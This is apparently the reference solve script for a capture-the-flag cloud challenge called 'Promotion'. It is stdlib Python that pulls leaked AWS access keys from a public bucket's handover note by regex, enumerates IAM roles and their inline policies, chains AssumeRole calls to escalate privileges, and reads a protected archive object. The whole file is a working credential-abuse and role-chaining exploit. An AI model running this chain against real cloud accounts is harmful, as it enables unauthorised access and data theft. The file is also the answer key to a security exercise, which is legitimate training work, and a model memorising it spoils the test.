"""Reference solve for Promotion.

Finds the leaked low-privilege key, walks the IAM role chain, and reads the
archive with the temporary credentials from the final role. Pure stdlib.
"""

import hashlib
import hmac
import json
import os
import re
import sys
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from datetime import datetime, timezone

BASE_URL = (
    sys.argv[1]
    if len(sys.argv) > 1
    else os.environ.get("BASE_URL", "http://127.0.0.1:8080")
).rstrip("/")

REGION = "us-east-1"
PUBLIC_BUCKET = "promotion"
HANDOVER_KEY = "staff/handover.txt"
USER_NAME = "intern"
IAM_VERSION = "2010-05-08"
STS_VERSION = "2011-06-15"


def _local(tag: str) -> str:
    return tag.rsplit("}", 1)[-1]


def _nodes(root, name: str):
    return [node for node in root.iter() if _local(node.tag) == name]


def _node(root, name: str):
    found = _nodes(root, name)
    if not found:
        raise SystemExit(f"missing XML element: {name}")
    return found[0]


def _text(root, name: str) -> str:
    return _node(root, name).text or ""


def _sign(key: bytes, message: str) -> bytes:
    return hmac.new(key, message.encode(), hashlib.sha256).digest()


def _signing_key(secret_key: str, date: str, service: str) -> bytes:
    key = _sign(("AWS4" + secret_key).encode(), date)
    key = _sign(key, REGION)
    key = _sign(key, service)
    return _sign(key, "aws4_request")


def signed_request(
    method: str,
    path: str,
    body: bytes,
    service: str,
    access_key: str,
    secret_key: str,
    session_token: str | None = None,
    s3: bool = False,
) -> str:
    """Send a SigV4-signed request through the gateway."""
    host = urllib.parse.urlsplit(BASE_URL + path).netloc
    now = datetime.now(timezone.utc)
    amz_date = now.strftime("%Y%m%dT%H%M%SZ")
    date = now.strftime("%Y%m%d")
    payload_hash = hashlib.sha256(body).hexdigest()

    headers = {"host": host, "x-amz-date": amz_date}
    if s3:
        headers["x-amz-content-sha256"] = payload_hash
    else:
        headers["content-type"] = "application/x-www-form-urlencoded"
    if session_token:
        headers["x-amz-security-token"] = session_token

    canonical_headers = "".join(
        f"{name}:{headers[name].strip()}\n" for name in sorted(headers)
    )
    signed_headers = ";".join(sorted(headers))
    canonical_request = "\n".join(
        [method, path, "", canonical_headers, signed_headers, payload_hash]
    )
    scope = f"{date}/{REGION}/{service}/aws4_request"
    string_to_sign = "\n".join([
        "AWS4-HMAC-SHA256",
        amz_date,
        scope,
        hashlib.sha256(canonical_request.encode()).hexdigest(),
    ])
    key = _signing_key(secret_key, date, service)
    signature = hmac.new(key, string_to_sign.encode(), hashlib.sha256).hexdigest()

    wire = {
        "Host": host,
        "X-Amz-Date": amz_date,
        "Authorization": (
            f"AWS4-HMAC-SHA256 Credential={access_key}/{scope}, "
            f"SignedHeaders={signed_headers}, Signature={signature}"
        ),
    }
    if s3:
        wire["X-Amz-Content-Sha256"] = payload_hash
    else:
        wire["Content-type"] = headers["content-type"]
    if session_token:
        wire["X-Amz-Security-Token"] = session_token

    request = urllib.request.Request(
        BASE_URL + path, data=body if body else None, headers=wire, method=method
    )
    with urllib.request.urlopen(request, timeout=15) as response:
        return response.read().decode()


def fetch(path: str) -> str:
    with urllib.request.urlopen(BASE_URL + path, timeout=15) as response:
        return response.read().decode()


def iam_call(action: str, ak: str, sk: str, **params) -> ET.Element:
    payload = {"Action": action, "Version": IAM_VERSION, **params}
    body = urllib.parse.urlencode(payload).encode()
    return ET.fromstring(signed_request("POST", "/", body, "iam", ak, sk))


def assume_role(role_arn: str, ak: str, sk: str, token: str | None = None) -> dict:
    body = urllib.parse.urlencode({
        "Action": "AssumeRole",
        "Version": STS_VERSION,
        "RoleArn": role_arn,
        "RoleSessionName": "promotion-probe",
    }).encode()
    root = ET.fromstring(signed_request("POST", "/", body, "sts", ak, sk, token))
    credentials = _node(root, "Credentials")
    return {name: _text(credentials, name) for name in (
        "AccessKeyId", "SecretAccessKey", "SessionToken"
    )}


def role_document(name: str, ak: str, sk: str) -> dict:
    root = iam_call("GetRole", ak, sk, RoleName=name)
    encoded = _text(root, "AssumeRolePolicyDocument")
    return json.loads(urllib.parse.unquote(encoded))


def role_inline_policies(name: str, ak: str, sk: str) -> list[dict]:
    root = iam_call("ListRolePolicies", ak, sk, RoleName=name)
    container = _node(root, "PolicyNames")
    names = [
        node.text for node in container
        if _local(node.tag) in {"member", "PolicyName"}
    ]
    documents = []
    for policy_name in names:
        root = iam_call("GetRolePolicy", ak, sk, RoleName=name, PolicyName=policy_name)
        encoded = _text(root, "PolicyDocument")
        documents.append(json.loads(urllib.parse.unquote(encoded)))
    return documents


def statement_resources(document: dict) -> list[str]:
    statement = document["Statement"]
    if isinstance(statement, dict):
        statement = [statement]
    resources = []
    for item in statement:
        value = item.get("Resource", [])
        if isinstance(value, str):
            value = [value]
        resources.extend(value)
    return resources


def main() -> None:
    note = fetch(f"/{PUBLIC_BUCKET}/{HANDOVER_KEY}")

    access_match = re.search(r"AWS_ACCESS_KEY_ID\s*=\s*(\S+)", note)
    secret_match = re.search(r"AWS_SECRET_ACCESS_KEY\s*=\s*(\S+)", note)
    if not access_match or not secret_match:
        raise SystemExit("could not find credentials in the handover note")
    ak, sk = access_match.group(1), secret_match.group(1)

    roles = iam_call("ListRoles", ak, sk)
    role_arns = {}
    for member in _nodes(roles, "member"):
        name_nodes = _nodes(member, "RoleName")
        arn_nodes = _nodes(member, "Arn")
        if name_nodes and arn_nodes:
            role_arns[name_nodes[0].text] = arn_nodes[0].text

    staging = None
    for name in role_arns:
        if USER_NAME in json.dumps(role_document(name, ak, sk)):
            staging = name
            break
    if not staging:
        raise SystemExit("no role trusts the leaked account")

    staging_policy = role_inline_policies(staging, ak, sk)
    release_arn = next(
        (
            resource
            for document in staging_policy
            for resource in statement_resources(document)
            if ":role/" in resource
        ),
        None,
    )
    if not release_arn:
        raise SystemExit("the staging role cannot point to a release role")
    release_name = release_arn.rsplit("/", 1)[-1]

    release_policy = role_inline_policies(release_name, ak, sk)
    flag_arn = next(
        (
            resource
            for document in release_policy
            for resource in statement_resources(document)
            if resource.startswith("arn:aws:s3:::")
        ),
        None,
    )
    if not flag_arn:
        raise SystemExit("the release role has no archive object")

    bucket_and_key = flag_arn[len("arn:aws:s3:::"):]
    bucket, key = bucket_and_key.split("/", 1)

    staging_creds = assume_role(role_arns[staging], ak, sk)
    release_creds = assume_role(
        release_arn,
        staging_creds["AccessKeyId"],
        staging_creds["SecretAccessKey"],
        staging_creds["SessionToken"],
    )

    flag = signed_request(
        "GET",
        f"/{bucket}/{urllib.parse.quote(key)}",
        b"",
        "s3",
        release_creds["AccessKeyId"],
        release_creds["SecretAccessKey"],
        release_creds["SessionToken"],
        s3=True,
    )
    print(flag.strip())


if __name__ == "__main__":
    main()
